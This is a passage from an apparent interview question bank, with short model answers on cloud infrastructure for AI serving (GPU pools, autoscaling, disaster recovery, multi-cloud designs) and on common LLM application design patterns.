**Q750.** What is cold start and how does it affect AI serving?

<!-- answer -->
> **Answer:** **Cold start** is the delay when a new server or container must start before it can handle requests — for AI, loading a large model into GPU memory can take minutes.
>
> Effect: slow responses during traffic spikes. Fix with warm spare capacity, faster model loading, and predictive scaling.

**Q751.** Explain GPU instance families and how you choose among them.

<!-- answer -->
> **Answer:** GPU instance families differ by GPU type (memory size and speed), number of GPUs, and price.
>
> Choose by: model size (does it fit in GPU memory?), needed speed (latency), throughput, availability in your region, and cost. Smaller models can use cheaper GPUs; very large models need high-memory GPUs or several GPUs.

**Q752.** What is a Kubernetes node pool and how do you design one for GPUs?

<!-- answer -->
> **Answer:** A **node pool** is a group of machines in a Kubernetes cluster with the same type.
>
> For GPUs: a separate GPU node pool with taints (so only GPU workloads run there), labels for GPU type, autoscaling (scale to zero if possible), and the GPU drivers/device plugin installed.

**Q753.** Define model serving vs. model hosting.

<!-- answer -->
> **Answer:**
>
> - **Model hosting:** keeping the model files stored and loaded on infrastructure.
> - **Model serving:** the software that handles live requests to the model — batching, queuing, streaming, scaling, and APIs (for example vLLM, TGI).
>
> Hosting is "where it lives"; serving is "how it answers requests."

**Q754.** What is an inference endpoint and what does it encapsulate?

<!-- answer -->
> **Answer:** An **inference endpoint** is an API URL that runs a model. It wraps: the model version, the hardware it runs on, scaling settings, authentication, networking, and monitoring. Apps just call the endpoint.

**Q755.** Explain blue/green vs. canary deployment for models.

<!-- answer -->
> **Answer:**
>
> - **Blue/green:** run the new model version (green) next to the old (blue), then switch all traffic at once (and back if needed).
> - **Canary:** send a small share of traffic to the new version first, watch metrics, then increase step by step.
>
> Canary is safer for AI because quality problems may only appear with real traffic.

**Q756.** What is infrastructure as code's role in AI platforms?

<!-- answer -->
> **Answer:** **Infrastructure as code (IaC)** — Terraform, Bicep, CloudFormation — defines cloud resources in files.
>
> For AI platforms: repeatable environments, consistent security settings, quick setup for new teams, review of changes, drift detection, and disaster recovery.

**Q757.** Define a service mesh and whether AI workloads need one.

<!-- answer -->
> **Answer:** A **service mesh** (Istio, Linkerd) manages service-to-service traffic: mTLS encryption, retries, timeouts, and observability.
>
> AI workloads don't always need one. It helps in large microservice platforms with strict security needs; for small systems it adds complexity.

**Q758.** What is an object store's role in an AI architecture?

<!-- answer -->
> **Answer:** **Object storage** (S3, Blob, GCS) stores large files cheaply: raw documents, processed data, model weights, embeddings exports, logs, and evaluation datasets. It is the main "data lake" storage behind AI systems.

**Q759.** Explain data lake vs. data warehouse vs. lakehouse in an AI context.

<!-- answer -->
> **Answer:**
>
> - **Data lake:** stores all raw data in any format, cheaply. Good for documents and model training data.
> - **Data warehouse:** stores clean, structured data for fast SQL analytics.
> - **Lakehouse:** combines both — lake storage with warehouse-like tables and SQL (Databricks, Fabric, Iceberg).
>
> For AI: the lake holds documents for RAG; the warehouse/lakehouse provides structured facts and metrics.

**Q760.** What is a managed vector search service vs. self-hosted, at an infrastructure level?

<!-- answer -->
> **Answer:**
>
> - **Managed:** the provider runs servers, scaling, backups, and upgrades. Faster to start, less ops work, more cost per unit, less control.
> - **Self-hosted:** you run it on your own VMs or Kubernetes. More control and maybe lower cost at scale, but you handle scaling, backups, upgrades, and on-call.

**Q761.** Define multi-cloud vs. hybrid cloud and which one AI customers actually mean.

<!-- answer -->
> **Answer:**
>
> - **Multi-cloud:** using more than one public cloud (AWS + Azure).
> - **Hybrid cloud:** combining on-premises infrastructure with public cloud.
>
> AI customers usually mean **hybrid** (sensitive data on-prem, models in the cloud) or "use a model from a different cloud than our main one," rather than running everything everywhere.

**Q762.** What is edge inference and when is it necessary?

<!-- answer -->
> **Answer:** **Edge inference** runs AI models on or near the device (phones, factory machines, stores) instead of in the cloud.
>
> Needed when: very low latency is required, connectivity is poor or missing, data must stay on-site for privacy, or sending data to the cloud is too costly.

**Q763.** Explain the network cost implications of cross-region AI traffic.

<!-- answer -->
> **Answer:** Moving data between regions costs money (data transfer fees) and adds latency. For AI, sending large prompts, documents, or embeddings across regions repeatedly can be costly. Keep data, retrieval, and inference in the same region when possible.

**Q764.** What is a quota and how does it differ from a rate limit in cloud AI services?

<!-- answer -->
> **Answer:**
>
> - **Quota:** the maximum capacity you are allowed (for example total tokens per minute for your account, or number of GPUs). Set by the provider; can be raised on request.
> - **Rate limit:** the speed limit that is enforced on requests over time.
>
> Quota is your allowance; rate limiting is how it is enforced moment to moment.

**Q765.** Define a well-architected review and its AI-specific dimensions.

<!-- answer -->
> **Answer:** A **well-architected review** checks a system against best practices: security, reliability, performance, cost, operations, and sustainability.
>
> AI-specific dimensions: model choice and evaluation, data governance and privacy, responsible AI (bias, safety), prompt and model versioning, guardrails, and AI cost management.

### 9.2 Intermediate & Scenario (Q766–Q820)

**Q766.** `[AWS]` Design a production AI architecture on AWS: name every service and justify it.

<!-- answer -->
> **Answer:**
>
> - **Route 53 + CloudFront + WAF:** DNS, edge caching, and attack protection.
> - **API Gateway + Cognito/IAM Identity Center:** front door and authentication.
> - **ECS/EKS or Lambda:** run the app and orchestration.
> - **Bedrock:** models (chat and embeddings) with Guardrails.
> - **OpenSearch:** hybrid vector + keyword search.
> - **S3 + Textract:** document storage and extraction.
> - **SQS/Step Functions:** ingestion queues and workflows.
> - **DynamoDB:** sessions and state.
> - **KMS, Secrets Manager:** encryption and secrets.
> - **VPC endpoints:** private access.
> - **CloudWatch, X-Ray, CloudTrail:** monitoring and audit.

**Q767.** `[MSFT]` Design a production AI architecture on Azure with Entra, AI Foundry, and AI Search.

<!-- answer -->
> **Answer:**
>
> - **Entra ID:** SSO, groups, conditional access, managed identities.
> - **Azure AI Foundry:** model deployments (OpenAI and other models), evaluations, agents.
> - **Azure AI Search:** hybrid search with security filters.
> - **App Service / Container Apps / AKS:** application hosting.
> - **API Management:** AI gateway (quotas, routing).
> - **Blob Storage, Functions:** documents and ingestion.
> - **Key Vault, Private Endpoints, Purview, Defender:** security and governance.
> - **Azure Monitor / Application Insights:** monitoring.

**Q768.** `[GOOG]` Design a production AI architecture on Google Cloud with Vertex AI and GKE.

<!-- answer -->
> **Answer:**
>
> - **Vertex AI:** models (Gemini and others), embeddings, Vector Search or Vertex AI Search, evaluation.
> - **GKE:** hosting apps, orchestration, and any self-hosted models (GPU node pools).
> - **Cloud Storage + Document AI:** documents and parsing.
> - **Pub/Sub + Dataflow:** ingestion pipelines.
> - **Cloud SQL/AlloyDB/Firestore:** app data and sessions.
> - **IAM, Workload Identity, VPC Service Controls, Secret Manager:** security.
> - **Cloud Logging/Monitoring:** operations.

**Q769.** Design a multi-cloud AI architecture and then argue why the customer probably shouldn't do it.

<!-- answer -->
> **Answer:** **Design:** an AI gateway that routes to models on two clouds, data in the primary cloud, identity federated across both, and IaC for both.
>
> **Why they probably shouldn't:** double the skills, tools, security work, and monitoring; data transfer costs; harder troubleshooting. Most benefits (resilience, model choice) can be achieved more cheaply with multi-region in one cloud plus API access to other models.

**Q770.** Design an AI architecture that must run identically on-premises and in the cloud.

<!-- answer -->
> **Answer:**
>
> - Package everything in **containers** on **Kubernetes** (same platform on-prem and cloud).
> - Use open-weight models served with the same serving software (vLLM).
> - Use portable components (Postgres/pgvector or OpenSearch, Kafka).
> - Same IaC/Helm charts with environment-specific config.
> - Same CI/CD pipeline deploying to both.

**Q771.** How do you architect for data residency across EU, US, and APAC with one codebase?

<!-- answer -->
> **Answer:**
>
> - One codebase deployed to separate **regional stacks** (EU, US, APAC).
> - Region config: which models, endpoints, and storage to use.
> - Users are routed to their home region; data never leaves it.
> - Logs and backups stay in-region.
> - Shared CI/CD deploys to all regions.

**Q772.** Design an autoscaling strategy for an inference service with 20:1 peak-to-trough traffic.

<!-- answer -->
> **Answer:**
>
> - Scale on queue length or concurrent requests, not CPU.
> - Keep a minimum warm capacity for the low point; scale up fast at peaks.
> - Pre-scale before known peaks (time-based).
> - Use queues to smooth bursts.
> - For self-hosted models, use API overflow for extreme peaks.

**Q773.** How do you handle GPU scarcity in capacity planning?

<!-- answer -->
> **Answer:**
>
> - Reserve capacity ahead (commitments) for the baseline.
> - Use multiple regions and GPU types.
> - Use smaller or quantized models that fit cheaper GPUs.
> - Use model APIs for overflow.
> - Plan months ahead and track lead times.

**Q774.** Design a disaster recovery plan with RTO of 1 hour and RPO of 5 minutes for an AI platform.

<!-- answer -->
> **Answer:**
>
> - **RPO 5 minutes:** continuous replication of databases and vector index changes to a second region (or replicated managed services); state stored in replicated stores.
> - **RTO 1 hour:** warm standby in the second region (infrastructure deployed by IaC, scaled down), automated failover scripts, DNS failover.
> - Second-region model access (same provider in another region, or a backup provider).
> - Test failover regularly.

**Q775.** How do you architect cross-region failover when the model provider's regions differ from yours?

<!-- answer -->
> **Answer:**
>
> - Map your regions to the provider's available regions.
> - Allow cross-region calls only where residency rules allow.
> - Use a backup provider available in your regions.
> - Configure the gateway to fail over to the nearest allowed provider region.
> - Test latency and quality of the fallback.

**Q776.** Design a Kubernetes architecture for hosting open-weight models with GPU sharing.

<!-- answer -->
> **Answer:**
>
> - GPU node pools with labels per GPU type.
> - Serve models with vLLM/TGI in pods.
> - Share GPUs: MIG partitions or time-slicing for small models; multiple models per GPU where memory allows.
> - Autoscaling (KEDA on queue depth) and cluster autoscaler.
> - Model weights cached on nodes for fast starts.

**Q777.** How would you architect a hybrid solution where embeddings are generated on-prem and stored in cloud?

<!-- answer -->
> **Answer:**
>
> - Run the embedding model on-prem (open-weight model on local GPUs).
> - Only vectors and minimal metadata go to the cloud vector store over a private link.
> - Keep the original text on-prem if required (cloud stores IDs only); fetch text on-prem at answer time.
> - Note: vectors can still leak information, so protect them.

**Q778.** Design the network architecture for zero public internet egress to a model provider.

<!-- answer -->
> **Answer:**
>
> - Workloads in private subnets with no internet gateway.
> - Use the model through a cloud service with **private endpoints** (PrivateLink).
> - Private DNS so the model endpoint resolves to private IPs.
> - Firewall/NACLs block all other outbound traffic.
> - Verify with network tests and logs.

**Q779.** How do you handle latency for global users when the model is served from two regions?

<!-- answer -->
> **Answer:**
>
> - Route users to the nearest of the two regions (latency-based DNS).
> - Stream responses so users see text quickly.
> - Keep retrieval data replicated in both regions.
> - Use edge caching for static content and cached answers.
> - Accept some extra latency for far-away users or add a third region if needed.

**Q780.** Design a caching and CDN strategy for AI-generated content.

<!-- answer -->
> **Answer:**
>
> - Cache AI-generated static content (images, reports, public summaries) on a CDN with cache headers.
> - Do not cache personalized content on shared CDN caches.
> - Use cache keys with version IDs; invalidate when content changes.
> - Pre-generate popular content.

**Q781.** How would you architect a system that must survive a full region outage?

<!-- answer -->
> **Answer:**
>
> - Deploy in at least two regions (active-active or warm standby).
> - Replicate data (databases, vector indexes, object storage).
> - Model access available in both regions.
> - Global load balancing with health checks.
> - Practice region failover.

**Q782.** Design the infrastructure for a nightly batch job processing 40M documents.

<!-- answer -->
> **Answer:**
>
> - Split 40M documents into many partitions.
> - Run a distributed job (Spark, Dataflow, AWS Batch, or Kubernetes jobs).
> - Use spot instances with checkpointing for cost.
> - Use batch APIs for model calls.
> - Track progress and retry failures.
> - Write results to object storage and load them into the index.

**Q783.** How do you architect storage tiering for a document corpus with 200TB of cold data?

<!-- answer -->
> **Answer:**
>
> - Hot data (recent and popular) on fast storage and indexed.
> - Warm data on standard storage.
> - Cold data (200TB) on archive storage classes (cheap); keep only metadata indexed.
> - Restore and index cold data on demand.
> - Lifecycle rules move data automatically.

**Q784.** Design an IaC structure for an AI platform used by 20 teams.

<!-- answer -->
> **Answer:**
>
> - **Modules:** reusable building blocks (network, GPU cluster, AI endpoint, vector DB, gateway access).
> - **Platform layer:** shared services managed by the platform team.
> - **Team layer:** each team's environment uses the modules with its own settings.
> - Separate state per team and environment.
> - CI/CD with policy checks for every change.

**Q785.** How do you handle environment parity when the model API has no test environment?

<!-- answer -->
> **Answer:**
>
> - Use the real provider in all environments, but with separate API keys, quotas, and budgets.
> - Use mocks for unit tests and recorded responses for integration tests.
> - Keep model versions the same across stage and prod.
> - Small, controlled real-API tests in staging.

**Q786.** Design the CI/CD pipeline for an AI application including evaluation gates.

<!-- answer -->
> **Answer:**
>
> 1. Build and unit tests.
> 2. Security scans.
> 3. **Evaluation gate:** run the eval suite; block if quality drops.
> 4. Deploy to staging; integration and load tests.
> 5. Approval.
> 6. Canary in production with quality and error monitoring.
> 7. Full rollout; automatic rollback on problems.

**Q787.** How do you architect secrets distribution across environments and clouds?

<!-- answer -->
> **Answer:**
>
> - Store secrets in each cloud's secret manager (or a central vault like HashiCorp Vault).
> - Services access them with workload identity (no keys in code).
> - Separate secrets per environment.
> - Automatic rotation.
> - Audit access.

**Q788.** Design a strategy for migrating an AI workload from one cloud to another.

<!-- answer -->
> **Answer:**
>
> 1. Inventory components and dependencies.
> 2. Choose equivalent services (or portable ones like Kubernetes).
> 3. Rebuild infrastructure with IaC in the new cloud.
> 4. Migrate data (and re-embed if models change).
> 5. Run both in parallel; compare results.
> 6. Switch traffic gradually; then shut down the old cloud.

**Q789.** How do you handle a cloud provider's AI service being deprecated?

<!-- answer -->
> **Answer:**
>
> - Track deprecation notices.
> - Find all workloads using it.
> - Pick a replacement (another service or portable option).
> - Test, migrate, and validate before the end date.
> - Use abstraction layers to make future moves easier.

**Q790.** Design an architecture where compliance requires all inference logs to remain in-country.

<!-- answer -->
> **Answer:**
>
> - Run logging and monitoring tools inside that country (regional deployments).
> - Configure log routing so nothing leaves the region.
> - Use providers with in-country processing.
> - Audit log destinations regularly.

**Q791.** How do you architect for FedRAMP or sovereign cloud requirements?

<!-- answer -->
> **Answer:**
>
> - Use the provider's government or sovereign cloud regions (for example AWS GovCloud, Azure Government).
> - Use only AI services authorized in those environments.
> - Strict identity, encryption, and logging controls.
> - Document controls for authorization (FedRAMP).
> - Plan for limited model availability.

**Q792.** Design a strategy for GPU cost efficiency using mixed instance types.

<!-- answer -->
> **Answer:**
>
> - Use the right GPU for each job: big GPUs for large models, cheaper GPUs for small models.
> - Spot GPUs for batch work.
> - Mix reserved (baseline) and on-demand (spikes).
> - Measure cost per request per GPU type and choose the best.

**Q793.** How would you architect model weight distribution to 50 edge locations?

<!-- answer -->
> **Answer:**
>
> - Store model weights in a central registry with versions and checksums.
> - Distribute through a CDN or regional caches to edge sites.
> - Edge devices download updates during quiet times and verify signatures.
> - Roll out in stages; keep the previous version for rollback.

**Q794.** Design an approach to keep 12 self-hosted model deployments patched and consistent.

<!-- answer -->
> **Answer:**
>
> - All deployments defined in IaC/Helm with the same base image.
> - Automated patching pipeline: update base images, test, roll out.
> - Central inventory of versions.
> - Drift detection and alerts.
> - Scheduled maintenance windows.

**Q795.** How do you monitor infrastructure health in a way that correlates with AI quality?

<!-- answer -->
> **Answer:**
>
> - Track infrastructure metrics (GPU usage, latency, errors) alongside quality metrics (eval scores, user feedback).
> - Show them on the same dashboard with the same time axis.
> - Alert when infrastructure changes line up with quality drops (for example timeouts cause fallback models).

**Q796.** Design a load testing strategy for an LLM-backed service.

<!-- answer -->
> **Answer:**
>
> - Use realistic prompts (real lengths and mix).
> - Simulate real traffic patterns (ramp up, peaks).
> - Measure TTFT, total latency, error rates, and throughput.
> - Watch rate limits and costs (use a budget).
> - Find the breaking point; test autoscaling.

**Q797.** How do you determine capacity requirements before launch with no production data?

<!-- answer -->
> **Answer:**
>
> - Estimate users, requests per user, and tokens per request (from similar systems or the pilot).
> - Add a safety margin (2–3×).
> - Load test to measure capacity per server.
> - Plan for fast scaling and set provider quotas in advance.

**Q798.** Design a queue-based architecture that smooths bursty inference demand.

<!-- answer -->
> **Answer:**
>
> - Requests go into a queue.
> - Worker pool processes at the model's safe rate.
> - Autoscale workers on queue depth.
> - Priorities for interactive vs. background.
> - Return a job ID for long jobs.

**Q799.** How do you handle a workload where 5% of requests need 10x the compute?

<!-- answer -->
> **Answer:**
>
> - Detect heavy requests early (large inputs, complex tasks).
> - Route them to a separate queue and worker pool (or async processing).
> - Keep normal requests on the fast path so they are not blocked.
> - Limit heavy requests per user.

**Q800.** Design an architecture for streaming inference over WebSockets at scale.

<!-- answer -->
> **Answer:**
>
> - WebSocket gateways that scale horizontally.
> - Sticky sessions or a shared session store.
> - Backend workers stream tokens through a message broker (for example Redis pub/sub) to the right connection.
> - Heartbeats and reconnects.
> - Limits per connection.

**Q801.** How do you architect connection pooling for high-concurrency model API access?

<!-- answer -->
> **Answer:**
>
> - Reuse HTTP connections (keep-alive) with a pool per provider.
> - Limit max connections to stay within rate limits.
> - Use async clients for high concurrency.
> - Set timeouts and handle errors.

**Q802.** Design an approach for zero-downtime index migration in a vector database.

<!-- answer -->
> **Answer:**
>
> - Build the new index next to the old one.
> - Copy or rebuild data; send new writes to both.
> - Test the new index.
> - Switch with an alias.
> - Keep the old one for rollback.

**Q803.** How do you architect backups for a vector store, and what does "restore" actually mean?

<!-- answer -->
> **Answer:**
>
> - Back up: regular snapshots of the vector index plus the source documents and metadata.
> - "Restore" means either loading the snapshot (fast) or **rebuilding** the index from source documents with the same embedding model (slow but complete).
> - Test restores regularly.

**Q804.** Design the observability infrastructure: metrics, logs, traces, and evals in one picture.

<!-- answer -->
> **Answer:**
>
> - **Metrics:** request rate, latency, errors, cost, GPU usage.
> - **Logs:** structured, redacted request logs.
> - **Traces:** each request's steps (retrieval, model, tools).
> - **Evals:** quality scores on sampled traffic.
>
> All linked by trace ID and shown together in dashboards.

**Q805.** How do you handle clock skew and ordering in a distributed AI pipeline?

<!-- answer -->
> **Answer:**
>
> - Do not rely on machine clocks for ordering.
> - Use sequence numbers or version numbers from the source.
> - Use one partition per entity to keep order.
> - Synchronize clocks (NTP) anyway, for logs.

**Q806.** Design a multi-tenant serving architecture with noisy-neighbor protection.

<!-- answer -->
> **Answer:**
>
> - Per-tenant rate limits and quotas.
> - Separate queues per tenant; fair scheduling.
> - Dedicated resources for large tenants.
> - Monitor per-tenant usage; throttle heavy tenants.

**Q807.** How would you architect for a customer that requires their own dedicated infrastructure?

<!-- answer -->
> **Answer:**
>
> - Separate account/subscription or cluster per customer.
> - Same IaC templates, deployed per customer.
> - Dedicated databases and encryption keys.
> - Central management for updates and monitoring.
> - Price it to cover the extra cost.

**Q808.** Design the infrastructure cost model for a dedicated-tenancy offering.

<!-- answer -->
> **Answer:** Per tenant monthly cost:
>
> - Compute and GPUs (always on, sized for their peak).
> - Storage and databases.
> - Networking.
> - Model usage.
> - Monitoring and support staff time.
> - A share of platform costs.
>
> Add margin; set minimum contract size.

**Q809.** How do you architect a platform where teams can self-serve new AI environments in under an hour?

<!-- answer -->
> **Answer:**
>
> - A self-service portal or CLI.
> - Pre-approved IaC templates (golden path).
> - Automatic provisioning with security and networking built in.
> - Automatic API keys, quotas, and monitoring.
> - Policy checks run automatically, so no manual approval for standard requests.

**Q810.** Design a policy-as-code approach for AI infrastructure guardrails.

<!-- answer -->
> **Answer:**
>
> - Write rules as code (OPA, Sentinel, Azure Policy, AWS SCPs): for example "only approved regions," "private endpoints required," "GPU instances need cost tags."
> - Check in CI before deploy and in the cloud at runtime.
> - Block or alert on violations.

**Q811.** How do you handle drift between IaC and manually changed resources in AI environments?

<!-- answer -->
> **Answer:**
>
> - Detect drift regularly (Terraform plan, GitOps tools).
> - Alert on differences.
> - Either bring the change into IaC (if valid) or revert it.
> - Restrict manual changes in production with permissions.

**Q812.** Design a strategy for testing disaster recovery without impacting production.

<!-- answer -->
> **Answer:**
>
> - Test in a production-like staging environment.
> - Use game days with planned, limited failover tests.
> - Fail over a small share of traffic or one non-critical service first.
> - Restore backups into an isolated environment to test them.

**Q813.** How do you architect for a 30-second maximum cold start on a self-hosted 70B model?

<!-- answer -->
> **Answer:**
>
> - Store weights on fast local NVMe or pre-load them on nodes.
> - Use fast loading formats (safetensors) and parallel loading.
> - Keep warm standby pods.
> - Use smaller/quantized versions to load faster.
> - Pre-warm before predicted traffic.

**Q814.** Design an approach for serving 40 fine-tuned model variants efficiently.

<!-- answer -->
> **Answer:**
>
> - Use **LoRA adapters**: one base model on GPUs with many small adapters loaded as needed.
> - Serving frameworks that support multi-LoRA (vLLM).
> - Route each request to its adapter.
> - Cache popular adapters in GPU memory.

**Q815.** How would you architect for hardware heterogeneity across GPU generations?

<!-- answer -->
> **Answer:**
>
> - Label nodes by GPU type.
> - Benchmark each model on each GPU type.
> - Schedule models to GPUs that fit and perform well.
> - Use portable serving software.
> - Different builds (e.g., kernels) per hardware if needed.

**Q816.** Design a data pipeline architecture that feeds both analytics and AI retrieval.

<!-- answer -->
> **Answer:**
>
> - Ingest data once into a lakehouse (raw → cleaned layers).
> - Analytics reads cleaned tables.
> - The AI pipeline reads the same cleaned data, chunks and embeds it, and writes to a vector index.
> - Shared governance, quality checks, and lineage.

**Q817.** How do you handle schema evolution in a lakehouse feeding a RAG system?

<!-- answer -->
> **Answer:**
>
> - Use table formats that support schema evolution (Delta, Iceberg).
> - Add new columns as optional.
> - Update the RAG pipeline mapping when schemas change.
> - Validate schemas in the pipeline and alert on changes.
> - Re-index affected data if needed.

**Q818.** Design the infrastructure for a real-time AI feature with a 150ms p99 budget.

<!-- answer -->
> **Answer:**
>
> - Use a small, fast model (maybe self-hosted near the app) or precomputed results.
> - Keep everything in one region and zone; minimize network hops.
> - Cache aggressively.
> - Precompute embeddings and features.
> - Short prompts and very short outputs.
> - Measure p99 constantly.

**Q819.** Present a cloud strategy recommendation for enterprise AI to a CIO. What are the decision criteria?

<!-- answer -->
> **Answer:** Decision criteria:
>
> - Where data and existing systems already live.
> - Models and AI services available.
> - Security, compliance, and residency support.
> - Skills of the team.
> - Cost and commercial agreements.
> - Integration with productivity tools (Microsoft 365, Google Workspace).
> - Vendor lock-in and exit options.

**Q820.** Whiteboard the complete cloud reference architecture for an enterprise AI platform, including networking, identity, data, serving, and operations.

<!-- answer -->
> **Answer:**
>
> - **Networking:** landing zone, private subnets, private endpoints, egress control, on-prem links.
> - **Identity:** federated SSO, workload identities, least-privilege roles.
> - **Data:** object storage, lakehouse, document pipelines, vector search, encryption, classification.
> - **Serving:** AI gateway, managed model endpoints and/or GPU clusters, orchestration services, caching.
> - **Operations:** IaC, CI/CD with eval gates, monitoring (metrics, logs, traces, evals), cost management, DR, and governance policies.

---

[↑ Back to contents](#contents)

<a id="section-10"></a>

## Section 10 — Design Patterns (Q821–Q900)

### 10.1 Pattern Knowledge (Q821–Q855)

**Q821.** Describe the prompt chaining pattern and its failure modes.

<!-- answer -->
> **Answer:** **Prompt chaining:** split a task into steps, where each LLM call's output is the next call's input (for example: extract facts → summarize → translate).
>
> Failure modes: an error early in the chain carries through all later steps; outputs may not match the next step's expected format; more steps mean more latency and cost. Add validation between steps.

**Q822.** Explain the routing pattern and how you'd implement the router.

<!-- answer -->
> **Answer:** **Routing:** look at the request first, then send it to the right specialized path (prompt, model, or tool).
>
> Implement the router with simple rules, a small classifier, embeddings similarity to example intents, or a cheap LLM call that returns a category. Test its accuracy and have a default path.

**Q823.** Describe the parallelization pattern (sectioning and voting).

<!-- answer -->
> **Answer:**
>
> - **Sectioning:** split a task into independent parts and run them in parallel (for example check grammar, facts, and tone at the same time).
> - **Voting:** run the same task several times (or on several models) and combine the answers (majority vote) for more reliable results.
>
> Both use parallel calls for speed or reliability.

**Q824.** Explain the orchestrator-workers pattern.

<!-- answer -->
> **Answer:** An **orchestrator** LLM breaks a task into sub-tasks on the fly and sends them to **worker** LLMs (or agents). It collects their results and combines them. Good when you can't know the sub-tasks in advance (for example editing many files in a code change).

**Q825.** Describe the evaluator-optimizer loop and when it converges.

<!-- answer -->
> **Answer:** One LLM **generates** an answer; another **evaluates** it and gives feedback; the generator improves it; repeat.
>
> It converges when the evaluator has clear criteria and the feedback is specific (for example tests passing, rubric met). Stop after a max number of rounds or when scores stop improving.

**Q826.** Explain the reflection pattern and its cost implications.

<!-- answer -->
> **Answer:** **Reflection:** the model reviews its own output and improves it.
>
> Cost: each reflection round adds at least one more model call (often doubling cost and latency). Use it only when quality gains are worth it — for example high-value answers or when checks fail.

**Q827.** Describe the tool-use pattern and its preconditions.

<!-- answer -->
> **Answer:** **Tool use:** the model calls external functions (search, APIs, calculators) to get information or take actions.
>
> Preconditions: clear tool definitions, reliable tools with good error messages, permissions and security checks, and a loop in your code to run tools and return results.

**Q828.** What is the plan-and-execute pattern?

<!-- answer -->
> **Answer:** **Plan-and-execute:** the model first writes a complete plan (list of steps), then the system executes the steps one by one (possibly with a cheaper model). Replanning happens only if something fails. It's easier to review and control than step-by-step improvising.

**Q829.** Explain the tree-of-thoughts pattern and when it's worth the cost.

<!-- answer -->
> **Answer:** **Tree of thoughts:** the model explores several possible reasoning paths, evaluates them, and continues with the best ones (like exploring branches of a tree).
>
> Worth the cost only for hard problems with many possible approaches (puzzles, planning, complex math) where a single attempt often fails. It's expensive and slow.

**Q830.** Describe the self-consistency pattern.

<!-- answer -->
> **Answer:** **Self-consistency:** ask the same question several times (with some randomness) and choose the most common answer. It improves accuracy on reasoning tasks with one correct answer, at the cost of multiple calls.

**Q831.** What is the guardrail sandwich pattern?

<!-- answer -->
> **Answer:** **Guardrail sandwich:** put checks **before** the model (input filters: injection, PII, topic) and **after** the model (output filters: safety, PII, format, policy). The model is "sandwiched" between guardrails.

**Q832.** Explain the cascade pattern (cheap model first, escalate on low confidence).

<!-- answer -->
> **Answer:** **Cascade:** send every request to a cheap model first. If its confidence is high (or checks pass), use the answer; if not, escalate to a stronger, more expensive model. This saves cost because most requests stop at the cheap model.

**Q833.** Describe the ensemble pattern for high-stakes decisions.

<!-- answer -->
> **Answer:** **Ensemble:** use several models (or prompts) on the same input and combine their outputs — for example only act when all agree, or send disagreements to a human. Good for high-stakes decisions where errors are expensive.

**Q834.** What is the extract-then-reason pattern?

<!-- answer -->
> **Answer:** **Extract-then-reason:** first pull the needed facts from documents into a structured form (a table or JSON), then reason over those clean facts in a second step. It reduces confusion from long text and makes errors easier to find.

**Q835.** Explain the map-reduce pattern for long documents.

<!-- answer -->
> **Answer:** **Map-reduce:** split a long document into parts; process each part separately (**map**: for example summarize each section); then combine the results (**reduce**: summarize the summaries). Works for documents larger than the context window and runs in parallel.

**Q836.** Describe the refine pattern for iterative summarization.

<!-- answer -->
> **Answer:** **Refine:** summarize the first part, then go through the rest one part at a time, updating (refining) the running summary with each new part. Keeps context about earlier parts but is sequential (slower) and can lose early details.

**Q837.** What is the semantic router pattern?

<!-- answer -->
> **Answer:** **Semantic router:** routes requests by **meaning** using embeddings — compare the request's embedding with example phrases for each route and pick the closest. Fast and cheap compared to an LLM router.

**Q838.** Explain the fallback chain pattern.

<!-- answer -->
> **Answer:** **Fallback chain:** an ordered list of options — primary model → backup model → cached answer → simple search → human. If one fails (error, timeout, low quality), try the next. Keeps the service working during failures.

**Q839.** Describe the circuit breaker pattern applied to model providers.

<!-- answer -->
> **Answer:** Track errors and slow responses per model provider. When failures pass a threshold, **open** the breaker: stop calling that provider for a while and use a fallback. After a pause, test with a few requests (**half-open**); if they work, **close** it and return to normal.

**Q840.** What is the shadow mode pattern for safe rollout?

<!-- answer -->
> **Answer:** **Shadow mode:** run a new model/prompt/agent on real traffic **in the background**; users still see the old version's results. Compare outputs safely, then decide whether to release. No user impact during testing.

**Q841.** Explain the strangler fig pattern applied to AI migration.

<!-- answer -->
> **Answer:** **Strangler fig:** replace an old system gradually. Put a routing layer in front; move one feature at a time to the new AI-based system; keep the old system for the rest; eventually remove the old system. Low-risk migration.

**Q842.** Describe the anti-corruption layer pattern in an AI context.

<!-- answer -->
> **Answer:** An **anti-corruption layer** translates between your AI platform and messy external or legacy systems. It hides strange formats, codes, and protocols, so your AI code works with clean, consistent data and isn't "polluted" by legacy design.

**Q843.** What is the saga pattern and how does it apply to agent actions?

<!-- answer -->
> **Answer:** A **saga** is a multi-step process where each step has a matching **undo** (compensating) step. If step 4 fails, the system runs undo steps for 3, 2, and 1. For agents, this keeps systems consistent when a multi-system action fails halfway.

**Q844.** Explain the outbox pattern for reliable AI-triggered events.

<!-- answer -->
> **Answer:** **Outbox pattern:** when the AI triggers an event, write the event into an "outbox" table **in the same database transaction** as the data change. A separate worker reads the outbox and publishes events. This ensures events are never lost or sent without the data change.

**Q845.** Describe the CQRS pattern's relevance to AI read models.

<!-- answer -->
> **Answer:** **CQRS** separates writing data (commands) from reading data (queries), with different models for each.
>
> For AI: you can build special **read models** — for example summaries, embeddings, or AI-generated tags — from events, optimized for search and RAG, without changing the main write system.

**Q846.** What is the sidecar pattern and where does it appear in AI platforms?

<!-- answer -->
> **Answer:** A **sidecar** is a helper container that runs next to the main app in the same pod. In AI platforms it appears as: guardrail or PII filters, telemetry collectors, auth proxies, or model proxies — added without changing the app's code.

**Q847.** Explain the ambassador pattern for model provider access.

<!-- answer -->
> **Answer:** The **ambassador** is a local proxy that handles calls to an external service for the app. For model providers, it adds auth, retries, rate limits, logging, and routing, so the app just calls "localhost" and doesn't need to know provider details.

**Q848.** Describe the bulkhead pattern for tenant isolation.

<!-- answer -->
> **Answer:** **Bulkhead for tenants:** give each tenant (or tenant tier) separate resources — queues, worker pools, connection pools, or quotas — so one tenant's heavy use or failure can't slow down or break other tenants.

**Q849.** What is the write-ahead log pattern for agent durability.

<!-- answer -->
> **Answer:** **Write-ahead log (WAL):** before doing an action, the agent writes "I am about to do X" to a durable log; after, it writes "X done." If it crashes, it reads the log on restart to know what was finished and what to redo or check — so no work is lost or duplicated.

**Q850.** Explain the idempotency key pattern for agent tool calls.

<!-- answer -->
> **Answer:** Every side-effect tool call carries a unique **idempotency key** (for example run ID + step number). The receiving system stores processed keys. If the same key arrives again (a retry), it returns the earlier result instead of doing the action twice.

**Q851.** Describe the human approval queue pattern.

<!-- answer -->
